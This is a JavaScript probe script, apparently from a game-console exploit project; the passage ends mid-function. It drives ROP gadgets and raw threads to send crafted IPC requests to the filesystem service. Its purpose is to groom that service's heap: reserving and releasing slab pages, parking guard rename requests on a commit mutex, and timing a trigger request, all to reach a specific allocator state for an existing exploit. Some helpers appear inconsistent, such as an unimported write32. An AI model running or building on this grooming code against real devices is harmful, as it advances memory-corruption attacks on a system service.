// Probe the guard dose: what a path request with a 0x301 path costs the allocator,
// and whether the cost shows in the cmd 1009 counters at all.
//
// Usage: npm run send -- --entry llm/bench-probes/probe-guard-dose.mjs <console-ip>
//
// Every counter of cmd 1009 is captured before the window, right after every
// worker published its completion byte, and once more after settling. A counter
// that only rises keeps its high-water mark between two reads, so the middle read
// brackets the whole request lifetime and no poll has to land inside a handler.
//
// Arms, all with a path that resolves to an absent entry:
//   none      no request, measures what a read-only window picks up on its own
//   rename1   one cmd 5 with two 0x301 inputs, the production guard shape
//   rename2   two of them, on two sessions
//   getentry  one cmd 7 with one 0x301 input, the production trigger shape
//
// Frames, packets and thread stacks are allocated once per guard and reused, the
// way the production wave does it. Allocating them per repetition exhausted the
// game heap and left every worker with a null frame, which looks like a silent
// worker: no send, no completion byte, no reply.

import coreRuntime from "../../src/core/runtime.mjs";

const {
    allocPage,
    applyCmifContext,
    beginAllocationTracking,
    borrowThreadScheduling,
    buildRawFrame,
    call_rop,
    cloneObject,
    closeDomainObjectNow,
    closeHandle,
    cmifReply,
    createRawWorker,
    endAllocationTracking,
    freeTrackedAllocations,
    getMountHandle,
    ipcCreateDirectory,
    ipcDeleteDirectoryRecursively,
    ipcCommit,
    ipcCreateFile,
    ipcDeleteFileChecked,
    ipcOpenFile,
    log,
    normalizedPath,
    openFspSession,
    prepPacket,
    read8,
    frameArgSlot,
    read32,
    readFrameResult,
    sendIPC,
    startRawWorker,
    waitMs,
    waitRawThread,
    write16,
    write8,
    write64,
    writeStr,
    writeXDesc
} = coreRuntime;

const PATH_BYTES = 0x301;
const PATH_CHARS = 0x300;
const ARMS = [
    {name: "none", kind: "none", workers: 0},
    {name: "pageres", kind: "pageres", workers: 2},
    {name: "storage", kind: "storage", workers: 0},
    {name: "frag301", kind: "frag", workers: 0, size: 0x301},
    {name: "frag800", kind: "frag", workers: 0, size: 0x800},
    {name: "commit8", kind: "commit", workers: 0, count: 8},
    {name: "dirty64", kind: "dirty", workers: 0},
    {name: "forkguard", kind: "forkguard", workers: 0, saturate: 0},
    {name: "satguard256", kind: "forkguard", workers: 0, saturate: 256},
    {name: "satguard12800", kind: "forkguard", workers: 0, saturate: 12800},
    {name: "lockonly", kind: "locked", workers: 0, guards: 0},
    {name: "locked1", kind: "locked", workers: 0, guards: 1},
    {name: "locked2", kind: "locked", workers: 0, guards: 2},
    {name: "locked3", kind: "locked", workers: 0, guards: 3},
    {name: "locked4", kind: "locked", workers: 0, guards: 4},
    {name: "wave4c", kind: "wave4", workers: 4, guards: 0},
    {name: "wave4", kind: "wave4", workers: 4, guards: 2},
    {name: "rename1", kind: "rename", workers: 1},
    {name: "rename2", kind: "rename", workers: 2},
    {name: "getentry", kind: "getentry", workers: 1}
];
const REPS = 2;
const SETTLE_MS = 5;
const DONE_SLICE_MS = 2;
const DONE_SLICES = 300;
const FRAME_STEP_RESULTS = 2;
const FRAME_RESULT_BASE = 0x800;
// Gate offsets inside the signal page, then the per-worker completion bytes.
const GATE_COMMIT_RELEASE = 0x400n;
const GATE_COMMIT_LAUNCHED = 0x408n;
const GATE_GROUP_RELEASED = 0x410n;
const DONE_COMMIT = 0x500n;
const DONE_GUARD0 = 0x508n;
const DONE_GUARD1 = 0x510n;
const DONE_TRIGGER = 0x518n;
// The fork's spread: guards at 150 us and 300 us after the release gate.
const GUARD_DELAY_0_NS = 50000n;
const GUARD_DELAY_1_NS = 100000n;
const RELEASE_LEAD_NS = 200000n;
const TRIGGER_DELAY_NS = 300000n;
const TRIGGER_PATH_BYTES = 0x800;
const DIRTY_BLOCKS = 64;
const DIRTY_BLOCK_BYTES = 0x4000;
const GUARD_SESSIONS = 4;
const PAGE_OBJECTS = 128;
const DEVICE_OPEN_CMD = 400;
const RENAME_CMD = 5;
const GETENTRY_CMD = 7;
const PATH_ABSENT = 0x202;
const SCRATCH_DIR = "/NS2_DOSE";

function hex(value) {
    if (value === null || value === undefined) {
        return "?";
    }

    if (typeof value === "bigint") {
        return "0x" + value.toString(16);
    }

    return "0x" + Number(value).toString(16);
}

/*
 * One cmd 1009 request, not two. The shared readAllocationCounters helper reads
 * twice to defeat a stale reply and returns the second answer, but every counter
 * is cleared by the read itself, so the first answer is the only one that covers
 * the window we care about and the second covers an empty interval. Reading once
 * turns each call into a fresh lower bound: whatever happens between two calls
 * shows up in the later one, even if it was already freed.
 */
function readCounters(readerSession, pktBuf) {
    prepPacket(pktBuf, 4, 8, [[16, 0x49434653], [24, 1009]]);
    sendIPC(readerSession, pktBuf);

    const reply = cmifReply(pktBuf);

    if (reply.result !== 0) {
        return null;
    }

    const values = [];

    for (let index = 0; index < 16; index++) {
        values.push(Number(read64(pktBuf + BigInt(reply.data + index * 8))));
    }

    return values;
}

/*
 * A path packet in the shape the production wave uses: one X descriptor of 0x301
 * for GetEntryType, two for RenameFile. Every production worker packet carries a
 * CMIF context, and a type-4 request sent from a raw thread came back without a
 * reply, so the context is applied here too.
 */
function buildPathPacket(packet, kind, source, destination) {
    if (kind === "rename") {
        prepPacket(packet, (4 | (2 << 16)) >>> 0, 8, [[32, 0x49434653], [40, RENAME_CMD]]);
        writeXDesc(packet, 8, source, PATH_BYTES);
        writeXDesc(packet, 16, destination, PATH_BYTES, 1);
    } else {
        prepPacket(packet, (4 | (1 << 16)) >>> 0, 8, [[16, 0x49434653], [24, GETENTRY_CMD]]);
        writeXDesc(packet, 8, source, PATH_BYTES);
    }

    applyCmifContext(packet, 9);
}

/*
 * The workers no longer wait on a start gate. A gate has to be signalled from the
 * payload, and a forgotten signal cost every worker its five-second timeout on the
 * first attempts. The thread start order is enough: the first worker enters its
 * send, and the second follows while the first is still pending.
 */
function makeSignalPage() {
    const page = allocPage(0x1000);

    call_rop(coreRuntime.GADGET_MEMSET, page, 0n, 0x1000n);
    return page;
}

function clearSignalPage(page) {
    call_rop(coreRuntime.GADGET_MEMSET, page, 0n, 0x1000n);
}

function doneSlot(page, index) {
    return page + 0x200n + BigInt(index) * 8n;
}

function resetFrameResults(frame) {
    for (let index = 0; index < FRAME_STEP_RESULTS; index++) {
        write64(frame + BigInt(FRAME_RESULT_BASE + index * 8), coreRuntime.FRAME_SENTINEL);
    }
}

function frameSteps(frame) {
    const steps = [];

    for (let index = 0; index < FRAME_STEP_RESULTS; index++) {
        const value = readFrameResult(frame, index);

        steps.push(value === coreRuntime.FRAME_SENTINEL ? "pending" : hex(value));
    }

    return steps.join("/");
}

/*
 * Allocate everything a guard needs once. The frame carries the packet address and
 * the session handle, both of which never change, so the frame is built once and
 * only the packet content is rebuilt before each send.
 */
function prepareGuard(guard, signalPage) {
    const packet = allocPage(0x2000);
    const prepared = {
        guard, packet,
        done: doneSlot(signalPage, guard.index),
        frame: 0n,
        size: 0,
        backup: 0n,
        handleSlot: 0n,
        count: 2
    };
    const built = buildRawFrame([
        { fn: coreRuntime.IPC_SEND_DISPATCHER, args: [0n, packet, 0x1000n, 0n] },
        { fn: coreRuntime.GADGET_MEMSET, args: [prepared.done, 1n, 1n, 0n] }
    ]);

    prepared.frame = built.frame;
    prepared.size = built.size;
    prepared.handleSlot = frameArgSlot(prepared.frame, prepared.count, 0, 0);

    /*
     * A sent worker mutates its own frame, so a second run needs the pristine
     * bytes back. Without this restore the second send fails with 0xCA01, which is
     * exactly what the production orchestrator avoids with its frame backups.
     */
    prepared.backup = allocPage(prepared.size);
    call_rop(coreRuntime.GADGET_MEMCPY, prepared.backup, prepared.frame, BigInt(prepared.size));

    return prepared;
}

/*
 * Patch the session handle into the frame. A fresh clone per send keeps the server
 * side session state out of the measurement: reusing one handle made the second
 * send fail with 0xCA01.
 */
function patchHandle(prepared, handle) {
    write64(prepared.handleSlot, BigInt(handle));
}

/*
 * A worker whose only job is to send cmd 10. Its send returns when the commit is
 * over, so the guard workers must be launched while it is still in flight: the
 * save-wide mutex the commit holds is what keeps the two rename handlers parked
 * with their four path buffers still allocated.
 */
function prepareCommitWorker(signalPage) {
    const packet = allocPage(0x2000);
    const done = signalPage + 0x300n;
    const built = buildRawFrame([
        { fn: coreRuntime.IPC_SEND_DISPATCHER, args: [0n, packet, 0x1000n, 0n] },
        { fn: coreRuntime.GADGET_MEMSET, args: [done, 1n, 1n, 0n] }
    ]);
    const prepared = {packet, done, frame: built.frame, size: built.size,
        backup: allocPage(built.size), count: 2};

    prepPacket(packet, 4, 8, [[16, 0x49434653], [24, 10]]);
    call_rop(coreRuntime.GADGET_MEMCPY, prepared.backup, prepared.frame, BigInt(built.size));
    prepared.handleSlot = frameArgSlot(prepared.frame, prepared.count, 0, 0);
    return prepared;
}

/*
 * Dirty the commit file without committing: one byte in each of 64 distinct
 * 16-KiB blocks, exactly the fork's write shape. The dirty state stays pending
 * until the commit runs inside the window.
 */
/*
 * Re-dirty the same 64 blocks without committing. Once the block cache is warm the
 * writes cost nothing in c5, which is the fork's steady state: their wave reuses
 * one commit file, so the only movement left in the window is the guards.
 */
function redirtyFile(session, pkt, source) {
    const fileHandle = ipcOpenFile(session, SCRATCH_DIR + "/locked", 2);

    if (!fileHandle) {
        return false;
    }

    for (let index = 0; index < DIRTY_BLOCKS; index++) {
        writeOneByteAt(fileHandle, pkt, source, index * DIRTY_BLOCK_BYTES);
    }

    closeHandle(fileHandle);
    return true;
}

function prepareDirtyFile(session, pkt, source) {
    const path = SCRATCH_DIR + "/locked";
    const created = ipcCreateFile(session, path, DIRTY_BLOCKS * DIRTY_BLOCK_BYTES);

    if (created !== 0) {
        return false;
    }

    const fileHandle = ipcOpenFile(session, path, 2);

    if (!fileHandle) {
        return false;
    }

    for (let index = 0; index < DIRTY_BLOCKS; index++) {
        writeOneByteAt(fileHandle, pkt, source, index * DIRTY_BLOCK_BYTES);
    }

    closeHandle(fileHandle);
    return true;
}

/*
 * Commit in the window, with or without the guards. The difference between the
 * two arms is what the guards cost while the mutex holds them, which is the only
 * number that can reach 0xcc0.
 */
async function runLockedArm(arm, resources) {
    const {mount, signalPage, prepared, readerSession, pktBuf, scheduling, commitWorker} = resources;
    const rows = [];

    for (let rep = 0; rep < REPS; rep++) {
        clearSignalPage(signalPage);
        await waitMs(SETTLE_MS);

        const session = cloneObject(mount.handle, mount.objId);
        const source = allocPage(0x100);
        const pkt = allocPage(0x2000);

        write8(source, 0x66n);

        if (!session || !prepareDirtyFile(session, pkt, source)) {
            rows.push({arm: arm.name, rep, error: "dirty-file-failed"});
            continue;
        }

        const senders = prepared.slice(0, arm.guards);

        senders.forEach(sender => buildPathPacket(sender.packet, "rename",
                                                  sender.guard.source, sender.guard.destination));

        const handles = senders.map(() => cloneObject(mount.handle, mount.objId));
        const commitHandle = cloneObject(mount.handle, mount.objId);
        const base = readCounters(readerSession, pktBuf);

        /*
         * No sleep between the two sends. The commit request reaches the FS first,
         * each guard allocates its two path chunks, then both park on the save
         * mutex the commit holds. A sleep here let the commit finish first, and the
         * guards then serialised, capping the low-water at one guard's cost.
         */
        const commit = launchGuard(commitWorker, commitHandle, scheduling);

        const active = senders.map((sender, index) =>
            launchGuard(sender, handles[index], scheduling));

        const waited = [];

        for (const sender of senders) {
            waited.push(await waitForDone(sender.done));
        }

        const peak = readCounters(readerSession, pktBuf);
        const commitWaited = await waitForDone(commitWorker.done);
        const replies = senders.map(sender => {
            const reply = cmifReply(sender.packet);

            return {result: Number(reply.result) >>> 0, command: RENAME_CMD,
                steps: frameSteps(sender.frame)};
        });
        const commitReply = Number(cmifReply(commitWorker.packet).result) >>> 0;

        const joined = [...active, commit].map(worker =>
            waitRawThread(worker.handle, 1000000000n));

        handles.forEach(handle => handle && closeHandle(handle));
        closeHandle(commitHandle);

        await waitMs(SETTLE_MS);

        const settled = readCounters(readerSession, pktBuf);

        ipcDeleteFileChecked(session, SCRATCH_DIR + "/locked");
        ipcCommit(session);
        closeHandle(session);

        rows.push({arm: arm.name, kind: arm.kind, rep,
            base, peak, after: settled, settled,
            charge: counterDelta(base, peak),
            page: [], tail: counterDelta(peak, settled),
            opened: arm.guards, failures: 0,
            commitWaited, commitReply,
            waited, joined, replies});
    }

    return rows;
}

/*
 * The fork's grooming wave, four workers and nothing else:
 *
 *   commit   waits for commitRelease, signals commitLaunched, sends cmd 10
 *   guard0   waits for groupReleased, sleeps 150 us, sends its rename
 *   guard1   waits for groupReleased, sleeps 300 us, sends its rename
 *   trigger  releases the commit, waits for it, releases the guards, sleeps,
 *            then sends its own path request
 *
 * The guards allocate their two 0x301 buffers before they take the directory, then
 * park on the mutex the commit holds, so four chunks stay live while the trigger
 * allocates below them. That is the whole dose, and it is why the wave needs the
 * commit: without it the two renames serialise and only one pair is ever live.
 */
function waveWait(signalPage, offset) {
    return { fn: coreRuntime.F_WaitForAddress,
        args: [signalPage + offset, 0n, 1n, 5000000000n] };
}

function waveSignal(signalPage, offset) {
    return { fn: coreRuntime.F_SignalToAddress,
        args: [signalPage + offset, 1n, 0n, 0x7FFFFFFFn] };
}

function waveSleep(ns) {
    return { fn: coreRuntime.F_Sleep, args: [ns, 0n, 0n, 0n] };
}

function waveSend(packet) {
    return { fn: coreRuntime.IPC_SEND_DISPATCHER, args: [0n, packet, 0x1000n, 0n] };
}

function waveDone(signalPage, offset) {
    return { fn: coreRuntime.GADGET_MEMSET, args: [signalPage + offset, 1n, 1n, 0n] };
}

/*
 * Build one wave worker once. The frame is restored from a pristine copy before
 * every run, the same way the production wave does it, and the session handle is
 * patched at the send step's first argument.
 */
function prepareWaveWorker(steps, sendIndex, packet) {
    const built = buildRawFrame(steps);
    const worker = {packet, frame: built.frame, size: built.size,
        count: built.count, backup: allocPage(built.size)};

    call_rop(coreRuntime.GADGET_MEMCPY, worker.backup, worker.frame, BigInt(built.size));
    worker.handleSlot = frameArgSlot(worker.frame, worker.count, sendIndex, 0);
    return worker;
}

function launchWaveWorker(worker, handle, scheduling) {
    call_rop(coreRuntime.GADGET_MEMCPY, worker.frame, worker.backup,
             BigInt(worker.size));
    write64(worker.handleSlot, BigInt(handle));

    const raw = createRawWorker(worker.frame, scheduling);

    startRawWorker(raw);
    return raw;
}

function buildTriggerPacket(packet, source) {
    prepPacket(packet, (4 | (1 << 16)) >>> 0, 8, [[16, 0x49434653], [24, GETENTRY_CMD]]);
    writeXDesc(packet, 8, source, TRIGGER_PATH_BYTES);
}

async function runFourWorkerArm(arm, resources) {
    const {mount, signalPage, prepared, readerSession, pktBuf, scheduling,
        waveWorkers, triggerPacket, triggerSource} = resources;
    const rows = [];
    const session = cloneObject(mount.handle, mount.objId);
    const source = allocPage(0x100);
    const pkt = allocPage(0x2000);

    write8(source, 0x66n);

    /*
     * Warm-up outside the window: create the commit file, dirty it once and commit
     * it. From then on the same blocks stay cached, so re-dirtying them is free and
     * the commit inside the window releases nothing.
     */
    const prepared0 = session && prepareDirtyFile(session, pkt, source);

    if (prepared0) {
        ipcCommit(session);
    }

    for (let rep = 0; rep < REPS; rep++) {
        clearSignalPage(signalPage);
        await waitMs(SETTLE_MS);

        if (!prepared0 || !redirtyFile(session, pkt, source)) {
            rows.push({arm: arm.name, rep, error: "dirty-file-failed"});
            continue;
        }

        const senders = prepared.slice(0, arm.guards);

        senders.forEach(sender => buildPathPacket(sender.packet, "rename",
                                                  sender.guard.source, sender.guard.destination));
        buildTriggerPacket(triggerPacket, triggerSource);

        const handles = senders.map(() => cloneObject(mount.handle, mount.objId));
        const commitHandle = cloneObject(mount.handle, mount.objId);
        const triggerHandle = cloneObject(mount.handle, mount.objId);
        const base = readCounters(readerSession, pktBuf);
        const active = [launchWaveWorker(waveWorkers.commit, commitHandle, scheduling)];

        if (handles.length > 0) {
            active.push(launchWaveWorker(waveWorkers.guard0, handles[0], scheduling));
        }

        if (handles.length > 1) {
            active.push(launchWaveWorker(waveWorkers.guard1, handles[1], scheduling));
        }

        active.push(launchWaveWorker(waveWorkers.trigger, triggerHandle, scheduling));

        const triggerWaited = await waitForDone(signalPage + DONE_TRIGGER);
        const peak = readCounters(readerSession, pktBuf);
        const replies = senders.map(sender => {
            const reply = cmifReply(sender.packet);

            return {result: Number(reply.result) >>> 0, command: RENAME_CMD,
                steps: frameSteps(sender.frame)};
        });
        const triggerResult = Number(cmifReply(triggerPacket).result) >>> 0;
        const commitResult = Number(cmifReply(waveWorkers.commit.packet).result) >>> 0;

        const joined = active.map(worker => waitRawThread(worker.handle, 2000000000n));

        handles.forEach(handle => handle && closeHandle(handle));
        closeHandle(commitHandle);
        closeHandle(triggerHandle);

        await waitMs(SETTLE_MS);

        const settled = readCounters(readerSession, pktBuf);

        rows.push({arm: arm.name, kind: arm.kind, rep, wave: true,
            base, peak, after: settled, settled,
            charge: counterDelta(base, peak),
            tail: counterDelta(peak, settled),
            guards: arm.guards, opened: arm.guards, failures: 0,
            triggerWaited, triggerResult, commitResult,
            waited: [triggerWaited], joined, replies});
    }

    if (session) {
        ipcDeleteFileChecked(session, SCRATCH_DIR + "/locked");
        ipcCommit(session);
        closeHandle(session);
    }

    return rows;
}

function launchGuard(prepared, handle, scheduling) {
    call_rop(coreRuntime.GADGET_MEMCPY, prepared.frame, prepared.backup, BigInt(prepared.size));
    resetFrameResults(prepared.frame);
    patchHandle(prepared, handle);

    const worker = createRawWorker(prepared.frame, scheduling);

    startRawWorker(worker);
    return worker;
}

/*
 * Wait for the completion byte the worker writes right after its send returns.
 * waitMs runs on the game's event loop, so one slice is much longer than a
 * millisecond; the byte is the only reliable ordering signal we have.
 */
async function waitForDone(slot) {
    for (let slice = 1; slice <= DONE_SLICES; slice++) {
        if (Number(read8(slot)) & 0xff) {
            return slice;
        }

        await waitMs(DONE_SLICE_MS);
    }

    return 0;
}

function counterDelta(before, after) {
    const deltas = [];

    if (!before || !after) {
        return deltas;
    }

    for (let index = 0; index < before.length; index++) {
        const delta = before[index] - after[index];

        if (delta !== 0) {
            deltas.push({index, delta});
        }
    }

    return deltas;
}

function formatDeltas(deltas) {
    if (!deltas.length) {
        return "none";
    }

    return deltas.map(item => item.index + ":" +
        (item.delta > 0 ? "-" : "+") + "0x" + Math.abs(item.delta).toString(16)).join(",");
}

/*
 * Arms that need no worker: one synchronous request from the main thread. The
 * session is cloned before the baseline read, so its own 0x1c0 stays outside the
 * window, and the scratch and its cost are closed after the measurement.
 */
async function runInlineArm(arm, resources) {
    const {mount, readerSession, pktBuf, fragments} = resources;
    const rows = [];

    for (let rep = 0; rep < REPS; rep++) {
        await waitMs(SETTLE_MS);

        /*
         * OpenContentStorage lives on the fsp-srv root object, not on a save
         * IFileSystem: sending cmd 200 to a clone answers 0xc8 and opens nothing.
         * Every other inline arm is an IFileSystem command and takes a clone.
         */
        const session = arm.kind === "storage"
            ? openFspSession()
            : cloneObject(mount.handle, mount.objId);

        if (!session) {
            rows.push({arm: arm.name, rep, error: "session-unavailable"});
            continue;
        }

        const base = readCounters(readerSession, pktBuf);
        const packet = allocPage(0x2000);
        let opened = 0;
        let result = -1;
        let sent = 0;

        if (arm.kind === "storage") {
            prepPacket(packet, 4, 8, [[16, 0x49434653], [24, 200]]);
            sendIPC(session, packet);
            const reply = cmifReply(packet);

            result = Number(reply.result) >>> 0;
            opened = reply.moves.length ? reply.moves[0] : 0;
        }

        if (arm.kind === "frag") {
            prepPacket(packet, (4 | (1 << 16)) >>> 0, 8, [[16, 0x49434653], [24, 7]]);
            writeXDesc(packet, 8, fragments[arm.size], arm.size);
            sendIPC(session, packet);
            result = Number(cmifReply(packet).result) >>> 0;
        }

        if (arm.kind === "commit") {
            prepPacket(packet, 4, 8, [[16, 0x49434653], [24, 10]]);

            for (let index = 0; index < arm.count; index++) {
                prepPacket(packet, 4, 8, [[16, 0x49434653], [24, 10]]);
                sendIPC(session, packet);
                result = Number(cmifReply(packet).result) >>> 0;
                sent++;
            }
        }

        const measured = readCounters(readerSession, pktBuf);

        if (opened) {
            closeHandle(opened);
        }

        closeHandle(session);
        await waitMs(SETTLE_MS);

        const settled = readCounters(readerSession, pktBuf);

        rows.push({arm: arm.name, kind: arm.kind, rep, base, peak: measured,
            after: settled, charge: counterDelta(base, measured),
            restore: counterDelta(measured, settled),
            total: counterDelta(base, settled),
            waited: [], joined: [],
            replies: [{result, command: arm.kind === "commit" ? 10 : 7,
                steps: arm.kind + "/sent" + sent + "/opened" + (opened ? 1 : 0)}]});
    }

    return rows;
}

/*
 * Fill exactly one page with class-2 objects. 128 objects of 0x20 make 0x1000, so
 * releasing them hands the allocator a single whole page, which is the geometry
 * the fork builds its guards on. Opening goes through a domain session: cmd 0
 * converts, then one cmd 400 per object, each answering with one object id.
 */
function openPageReservation(pktBuf, count) {
    const session = openFspSession();

    if (!session) {
        return null;
    }

    prepPacket(pktBuf, 5, 8, [[16, 0x49434653], [24, 0], [32, 0]]);
    sendIPC(session, pktBuf);

    const converted = cmifReply(pktBuf);
    const root = converted.result === 0
        ? Number(read32(pktBuf + BigInt(converted.data))) >>> 0 : 0;

    if (!root) {
        closeHandle(session);
        return null;
    }

    const objects = [];
    let failures = 0;

    for (let index = 0; index < count; index++) {
        prepPacket(pktBuf, 4, 12, [
            [16, 1], [18, 0x10], [20, root], [32, 0x49434653], [40, DEVICE_OPEN_CMD]
        ]);
        write16(pktBuf + 0x12n, 16n);

        const transport = Number(sendIPC(session, pktBuf)) >>> 0;
        const result = Number(read32(pktBuf + 0x28n)) >>> 0;
        const objectCount = Number(read32(pktBuf + 0x10n)) >>> 0;
        const objectId = Number(read32(pktBuf + 0x30n)) >>> 0;

        if (transport !== 0 || result !== 0 || objectCount !== 1 || !objectId) {
            failures++;
            continue;
        }

        objects.push(objectId);
    }

    return {session, root, objects, failures};
}

/*
 * Rebuild the fork's guard request byte for byte. Their domain() re-boxes the
 * packet itself: the SFCI moves sixteen bytes down and a domain header takes its
 * place, word zero keeps the type and the descriptor count, and word one grows by
 * four. No CMIF context is applied, which is the second half of the difference.
 *
 * With two X descriptors the box lands at 0x20, so the domain header occupies
 * 0x20..0x2f, the SFCI sits at 0x30, the command at 0x38 and the input at 0x40.
 */
function buildDomainRenamePacket(packet, objectId, source, destination) {
    const descriptorCount = 2;
    const header = 0x20n;
    const box = 0x30n;
    const domainPayload = 16;

    for (let offset = 0n; offset < 0x100n; offset += 8n) {
        write64(packet + offset, 0n);
    }

    write32(packet, BigInt((4 | (descriptorCount << 16)) >>> 0));
    write32(packet + 4n, BigInt((8 + domainPayload / 4) >>> 0));
    writeXDesc(packet, 8, source, PATH_BYTES);
    writeXDesc(packet, 16, destination, PATH_BYTES, 1);
    write8(packet + header, 1n);
    write16(packet + header + 2n, BigInt(domainPayload));
    write32(packet + header + 4n, BigInt(objectId));
    write32(packet + header + 12n, 0n);
    write32(packet + box, 0x49434653n);
    write32(packet + box + 8n, BigInt(RENAME_CMD));
}

/*
 * Two questions in one arm. Without saturation it asks whether the fork's request
 * form alone makes the path buffers show up in the counters. With saturation it
 * asks whether an exhausted heap is what forces the class-42 slab to be carved.
 * The guard runs on the payload thread, so nothing but the request shape and the
 * heap state differs from the fork's wave.
 */
async function runForkGuardArm(arm, resources) {
    const {mount, prepared, readerSession, pktBuf} = resources;
    const rows = [];
    const guard = prepared[0].guard;

    for (let rep = 0; rep < REPS; rep++) {
        await waitMs(SETTLE_MS);

        const entry = readCounters(readerSession, pktBuf);
        let page = null;

        if (arm.saturate) {
            page = openPageReservation(pktBuf, arm.saturate);

            if (!page) {
                rows.push({arm: arm.name, rep, error: "saturation-open-failed"});
                continue;
            }
        }

        await waitMs(SETTLE_MS);

        const base = readCounters(readerSession, pktBuf);
        const packet = allocPage(0x2000);

        buildDomainRenamePacket(packet, mount.objId, guard.source, guard.destination);
        const transport = Number(sendIPC(mount.handle, packet)) >>> 0;

        /*
         * The domain reply puts its SFCO box where the request put the domain
         * header, so the result word sits at 0x28, not 0x38.
         */
        const domainMagic = Number(read32(packet + 0x20n)) >>> 0;
        const domainResult = Number(read32(packet + 0x28n)) >>> 0;
        const objectCount = Number(read32(packet + 0x30n)) >>> 0;
        const peak = readCounters(readerSession, pktBuf);

        await waitMs(SETTLE_MS);

        const settled = readCounters(readerSession, pktBuf);

        if (page) {
            page.objects.forEach(id => closeDomainObjectNow(page.session, id, pktBuf));
            closeHandle(page.session);
        }

        rows.push({arm: arm.name, kind: arm.kind, rep,
            base, peak, after: settled, settled,
            charge: counterDelta(base, peak),
            page: counterDelta(entry, base),
            tail: counterDelta(peak, settled),
            opened: page ? page.objects.length : 0,
            failures: page ? page.failures : 0,
            waited: [], joined: [],
            replies: [{result: transport, command: domainResult,
                steps: "t" + hex(transport) + "/sfco" + hex(domainMagic) +
                    "/r" + hex(domainResult) + "/objects" + objectCount}]});
    }

    return rows;
}

/*
 * IFile::Write with one map-alias input, the shape ipcWriteFileChecked uses.
 * A write option of zero leaves the block dirty without forcing a flush, which
 * is what the fork's commit writes rely on.
 */
function writeOneByteAt(fileHandle, pkt, source, offset) {
    const size = 1;
    const addrLow = Number(source & 0xFFFFFFFFn);
    const bWord2 = 1 |
        (Number((source >> 36n) & 0x7n) << 2) |
        (Number((BigInt(size) >> 32n) & 0xFn) << 24) |
        (Number((source >> 32n) & 0xFn) << 28);

    prepPacket(pkt, (4 | (1 << 20)) >>> 0, 0x0E, []);
    write32(pkt + 0x08n, BigInt(size));
    write32(pkt + 0x0Cn, BigInt(addrLow >>> 0));
    write32(pkt + 0x10n, BigInt(bWord2 >>> 0));
    write32(pkt + 0x20n, 0x49434653n);
    write32(pkt + 0x28n, 1n);
    write32(pkt + 0x30n, 0n);
    write64(pkt + 0x38n, BigInt(offset));
    write64(pkt + 0x40n, BigInt(size));

    const transport = Number(sendIPC(fileHandle, pkt)) >>> 0;

    if (transport !== 0) {
        return 0xFFFFFFFF;
    }

    return Number(cmifReply(pkt).result) >>> 0;
}

/*
 * The fork's commit: one dirty byte in each of 64 distinct 16-KiB blocks, then
 * cmd 10. This is the only heavy producer inside the wave window that the probe
 * never exercised, and 64 x 0x33 makes exactly the 0xcc0 the fork's gate expects.
 */
async function runDirtyArm(arm, resources) {
    const {mount, readerSession, pktBuf} = resources;
    const rows = [];

    for (let rep = 0; rep < REPS; rep++) {
        await waitMs(SETTLE_MS);

        const session = cloneObject(mount.handle, mount.objId);
        const path = SCRATCH_DIR + "/dirty";
        const bytes = DIRTY_BLOCKS * DIRTY_BLOCK_BYTES;

        if (!session) {
            rows.push({arm: arm.name, rep, error: "session-unavailable"});
            continue;
        }

        const created = ipcCreateFile(session, path, bytes);
        const fileHandle = created === 0 ? ipcOpenFile(session, path, 2) : 0;

        if (!fileHandle) {
            rows.push({arm: arm.name, rep, error: "file-open-failed:" + hex(created)});
            closeHandle(session);
            continue;
        }

        const source = allocPage(0x100);
        const pkt = allocPage(0x2000);
        let writes = 0;
        let failed = 0;

        write8(source, 0x66n);

        const base = readCounters(readerSession, pktBuf);

        for (let index = 0; index < DIRTY_BLOCKS; index++) {
            const result = writeOneByteAt(fileHandle, pkt, source,
                                          index * DIRTY_BLOCK_BYTES);

            writes++;

            if (result !== 0) {
                failed++;
            }
        }

        const afterWrites = readCounters(readerSession, pktBuf);

        /*
         * Close the file before committing. The save rejects cmd 10 while the
         * IFile is still open, and a rejected commit allocates nothing, which is
         * what made the first run of this arm report a zero delta.
         */
        closeHandle(fileHandle);
        await waitMs(SETTLE_MS);

        prepPacket(pkt, 4, 8, [[16, 0x49434653], [24, 10]]);
        sendIPC(session, pkt);
        const committed = Number(cmifReply(pkt).result) >>> 0;
        const afterCommit = readCounters(readerSession, pktBuf);

        const deleted = ipcDeleteFileChecked(session, path).result;
        const settledCommit = ipcCommit(session);

        await waitMs(SETTLE_MS);

        const settled = readCounters(readerSession, pktBuf);

        closeHandle(session);

        rows.push({arm: arm.name, kind: arm.kind, rep,
            base, peak: afterWrites, after: afterCommit, settled,
            writes, failed, committed, deleted, settledCommit,
            charge: counterDelta(afterWrites, afterCommit),
            page: counterDelta(base, afterWrites),
            tail: counterDelta(afterCommit, settled),
            waited: [], joined: [], replies: []});
    }

    return rows;
}

/*
 * The fork's wave in miniature: reserve a whole page, release it in band, then
 * fire the guards. The guard sessions are cloned before the release so their own
 * 0x1c0 does not land inside the window the page opens.
 */
async function runPageArm(arm, resources) {
    const {mount, signalPage, prepared, readerSession, pktBuf, scheduling} = resources;
    const rows = [];

    for (let rep = 0; rep < REPS; rep++) {
        clearSignalPage(signalPage);
        await waitMs(SETTLE_MS);

        const page = openPageReservation(pktBuf, PAGE_OBJECTS);

        if (!page) {
            rows.push({arm: arm.name, rep, error: "reservation-open-failed"});
            continue;
        }

        const senders = prepared.slice(0, arm.workers);

        senders.forEach(sender => buildPathPacket(sender.packet, "rename",
                                                  sender.guard.source, sender.guard.destination));

        const handles = senders.map(() => cloneObject(mount.handle, mount.objId));
        const base = readCounters(readerSession, pktBuf);

        /*
         * Release every object but the anchor at the last index, the fork's
         * RELEASE_ORDER. The anchor keeps the class-2 slab alive; the 127 freed
         * neighbours are what the next allocations walk over.
         */
        for (let index = 0; index < PAGE_OBJECTS - 1; index++) {
            closeDomainObjectNow(page.session, page.objects[index], pktBuf);
        }

        const released = readCounters(readerSession, pktBuf);
        const active = senders.map((sender, index) =>
            launchGuard(sender, handles[index], scheduling));

        const waited = [];

        for (const sender of senders) {
            waited.push(await waitForDone(sender.done));
        }

        const peak = readCounters(readerSession, pktBuf);
        const replies = senders.map(sender => {
            const reply = cmifReply(sender.packet);

            return {result: Number(reply.result) >>> 0, command: RENAME_CMD,
                steps: frameSteps(sender.frame)};
        });

        const joined = active.map(worker => waitRawThread(worker.handle, 1000000000n));

        handles.forEach(handle => {
            if (handle) {
                closeHandle(handle);
            }
        });

        await waitMs(SETTLE_MS);

        const settled = readCounters(readerSession, pktBuf);

        closeDomainObjectNow(page.session, page.objects[PAGE_OBJECTS - 1], pktBuf);
        closeHandle(page.session);

